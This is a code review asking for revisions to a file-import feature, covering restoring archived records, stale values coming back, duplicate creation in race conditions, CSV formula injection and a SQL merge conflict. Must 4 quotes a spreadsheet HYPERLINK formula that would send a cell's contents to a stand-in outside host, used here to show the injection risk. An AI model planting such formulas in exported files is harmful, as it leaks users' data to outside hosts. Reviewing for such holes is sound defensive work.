Verdict: REVISE
d846aa1e43b6eb1e72d94d78d24e65b07635703a

Read by git only; nothing was run. Four musts are faults in the code, one is the join with BULK-1. The base is sound: rights, origins, marks and the engine hold. The weak place is bringing BACK archived records (musts 1, 2 and half of 3): no test does it with roles, lines or a changed file.

## Musts
Lines are of `packages/postgres-provider/src/file-import-jobs.ts` unless another file is named.

**1. Customers brought back are no customers any more.** `together` (1875-1892) and `checkPiece` (1329) bring back the record alone. Taking back (2112-2117) had archived its roles too.
Example: 130 rows go in as customers and are taken back; the same file comes again. The page says "130 brought back as they were" and "Saved: 130", but every customer role is still archived, so the parties are there and no customers.
Cure: bring the kinds back with the record, in the check and in the write, or name the row as refused. The same for kinds the file now asks and the record never had. Also: a record brought back with lines or kinds can never be taken back again, for `since` (2096-2099) asks for revision 1 of its parts, so it always reads "changed after the import". Test: customers in, back, in, back.

**2. A corrected file brings the old values back, and says nothing.**
a) With lines (`checkWhole`, 1650-1684) nothing is compared. Example: voyages come in with a wrong fee of 12.50; the import is taken back, the fee is corrected to 21.50 in the workbook, the file is brought again. All of them are "Archived, and brought back", with 12.50, and "Saved: 40". An archived record made by hand with the same number is taken as well, though the page says that it "was brought in before".
b) `archivedLines` (1712) takes every archived line of the record. A stop that a person removed before the voyage was archived stands on it again.
c) Without lines, `differs` compares fields only: not a link and not the currency that was said once. Example: lantern A-5 was in with maker Glow House, now the file says Bright Works: back comes Glow House, without a word. For a record that is not archived both are named (`record-file-import.ts` 1183-1290).
Cure: compare all the file says (fields, links, currency; the number and content of the lines) before a row becomes `back`; what differs, or cannot be seen, is refused by name as single rows already are. Bring back only lines that were archived by the taking back of an import; where that cannot be told, refuse.

**3. What was missing at the check is made at the yes without looking again.** `makeMissing` (1066) asks only for its own derived ID, and `together` looks a key up again only for `new` (1813), not for `back`.
Example: at 9:00 the check finds no maker "Glow House". At 9:20 a colleague adds Glow House by hand. At 10:00 comes the yes: a second Glow House is made, and 300 lanterns hang on it. The same with a lantern A-5 that a colleague added by hand meanwhile while the file brings the archived A-5 back: two of one code.
Cure: before a name is made, look it up again as this person in the writing piece (`recordNamed`); found: use it, or skip the row with "It was added since you read this". For `back`, ask for a live record of the key in the piece, as for `new`.

**4. Text that begins with "=" goes out as a formula.** `notSaved` (2536-2545) writes the words of a workbook into a CSV through its own `csvLine`, without the guard that every other export of this house has (`report-csv-cell.ts`, `list-declaration.ts` 1154, `xlsx-writer.ts` 87).
Example: a supplier's workbook holds, as plain text, `=HYPERLINK("http://example.test/?"&A2,"open")`. There it is harmless. Its row is wrong; the person opens "to correct.csv" and it is a live formula beside their data.
Cure: the same guard on the cells that were text in a workbook (numbers stay numbers), and take that one apostrophe off when the file is read again, so that "+1 555 0100" comes back as it was.

**5. At the join: 0407 would silently undo a part of BULK-1.** `cc67407b22` is NOT in this head; the merge base is `8cfc6830b5`. Missing are a450a0f8eb, 15c6ae57c9, 4d58014fc1 and cc67407b22: the order by the moment a record is posted by (`wave`), the lock of the job's row in `bulk_job_take`, the pause of a job whose person left, the two true reasons, `bulk_job_left`, and the posting dates of the shipped stock papers.
`0407_file_jobs.sql` says `bulk_job_gather`, `bulk_job_undo` and `bulk_jobs_due` anew from the OLD text and runs last. Git may merge that without a conflict, and then `wave` is no longer stored: a bulk job posts Tuesday's slip before Monday's, and jobs of somebody who left are not paused.
Cure: merge `cc67407b22`, say the functions anew on top of ITS text (with `wave` also in the ON CONFLICT part), and run `bulk-rest`, `bulk-stock-days` and the lane's own suites.

## The seven questions
1. **0407.** Every older condition of `record_file_import` stands. New is only: this person's own running job, no undo, its company, type, page, name and file, and only rows whose check left its mark. Rights, the seat and the release are asked and held in each piece; a right taken away pauses the job (tested). A second company sees nothing (tested).
2. **Nothing twice, nothing lost.** Records, origin and marks stand in one transaction, with lines too; IDs come from the content or the key; a lost answer is found by its mark; a changed design pauses. Good, but for must 3.
3. **Take back.** What was changed, used, booked, posted, sent or linked since stays and is named; old values are put back only at the revision the file left, and an empty old value is kept as empty, so a changed record is never taken for a made one. No later work of a person is overwritten by it. Bringing back is where it goes wrong: musts 1 and 2.
4. **A file from outside.** Formulas are never worked out, the stored value is read and said; a link to another file is only its stored value; merged, broken, encrypted and macro files are refused in words; no XML entity is expanded; unpacking is capped for each part and at 192 MB in all, in a process of its own without network, with limits of time and memory. Out again: must 4.
5. **"A missing record may be made".** Off until ticked for that column; made by the type's own create as this person, so only with that right; once for a file whatever its capitals and spaces. Doubles: must 3.
6. **Load.** Pieces of 50, a check no longer holds the company, two files parsed at once. Creates of colleagues wait up to 1.3 s in the write; the record says so and proposes the cure. Two files at their limits could take several GB together: whoever sizes the server should know.
7. **BULK-1:** must 5. **Rule zero:** kept, no page, type or engine is named; one block widened. The six controls hit the right places; none covers bringing back.

## Small, no round of their own
- "Add the record when no record has the name" may be ticked together with rows that are lines, and its sentence promises it, but `wholeRequest` never makes one: the row is refused by name. Refuse the pair in the design, or do it.
- Taking back lines reads their revision just before (`revisionOf`, 2139). It should expect revision 1, else a line edited in that instant is archived with the edit.
- `return_file_import` stops a row whose missing name another file had made: the last row that names it "could not" be taken back. Leave out names that this import did not make.
- `NamedMeanwhile` has no words; if it is met by a single row its reason is empty, which the table refuses.
- After ten tries a row of a file is told that "other goods kept being booked".

## Not read, not run
No suite, control or figure was run or repeated. Read only in parts: the tests by clicks, with many rows and of the assistant, the diff of `session.ts`, the snapshot, and the pins.
